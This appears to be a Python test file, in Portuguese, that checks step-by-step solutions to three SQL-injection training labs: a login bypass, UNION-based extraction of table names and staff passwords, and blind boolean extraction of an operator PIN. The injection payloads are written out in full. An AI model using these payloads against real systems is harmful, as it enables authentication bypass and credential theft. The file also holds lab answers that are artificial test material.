"""Cada laboratório é resolvido pelo caminho descrito na solução, passo a passo."""
import re
from urllib.parse import quote


def find_flag(text):
    found = re.search(r"brecha\{[0-9a-f]{14}\}", text)
    return found.group(0) if found else None


def test_web_sqli_login(play):
    p = play("web-sqli-login")
    p.post("/entrar", email="x", senha="y")
    assert "erro" not in p.done()
    assert "SELECT" in p.post("/entrar", email="teste'", senha="y")
    assert "erro" in p.done()
    p.wrong("onde", "email")
    p.right("onde", "Senha")
    assert not find_flag(p.post("/entrar", email="' OR 1=1 -- ", senha="z"))
    assert "entrar" in p.done()
    p.right("sindico", find_flag(p.post("/entrar", email="' OR papel='sindico' -- ", senha="z")))
    p.choose("causa")
    p.closed()


def test_web_sqli_union(play):
    p = play("web-sqli-union")
    q = lambda s: p.get("/?q=" + quote(s))
    assert "reservada" not in q("edição")
    assert "reservada" in q("' OR 1=1 -- ")
    assert "Não foi possível" in q("' UNION SELECT 1,2,3 -- ")
    p.right("colunas", "4")
    table = re.search(r"equipe_\w+", q("' UNION SELECT name, sql, 3, 4 FROM sqlite_master -- ")).group(0)
    p.right("tabela", table)
    login, password = re.search(r"<td>([\w.]+)</td><td>(\w+)</td><td>gerência", q(f"' UNION SELECT usuario, senha, cargo, 4 FROM {table} -- ")).groups()
    p.right("gerente", login)
    p.right("caixa", find_flag(p.post("/equipe", usuario=login, senha=password)))
    p.choose("alcance")
    p.closed()


def test_web_sqli_cega(play):
    p = play("web-sqli-cega")
    assert "estrutura.sql" in p.get("/robots.txt")
    assert "pin_operador" in p.get("/instalacao/estrutura.sql")
    p.right("mapa", "ajustes")
    code, pin = p.data["code"], ""
    assert "Encomenda encontrada" in p.get(f"/?codigo={code}'+AND+1=1+--+")
    assert "Encomenda encontrada" not in p.get(f"/?codigo={code}'+AND+1=2+--+")
    p.choose("pergunta")
    for pos in range(1, 7):
        r = p.act("automatizar", raw=f"GET /?codigo={code}'+AND+(SELECT+substr(valor,{pos},1)+FROM+ajustes+WHERE+nome='pin_operador')='§0§'--+ HTTP/1.1\nHost: rotasul.test\n\n",
                  payloads=[str(n) for n in range(10)], contem="Encomenda encontrada")
        pin += next(x["payload"] for x in r["results"] if x["match"])
    p.right("pin", pin)
    p.right("galpao", find_flag(p.post("/operador", pin=pin)))
    p.choose("defesa")
    p.closed()
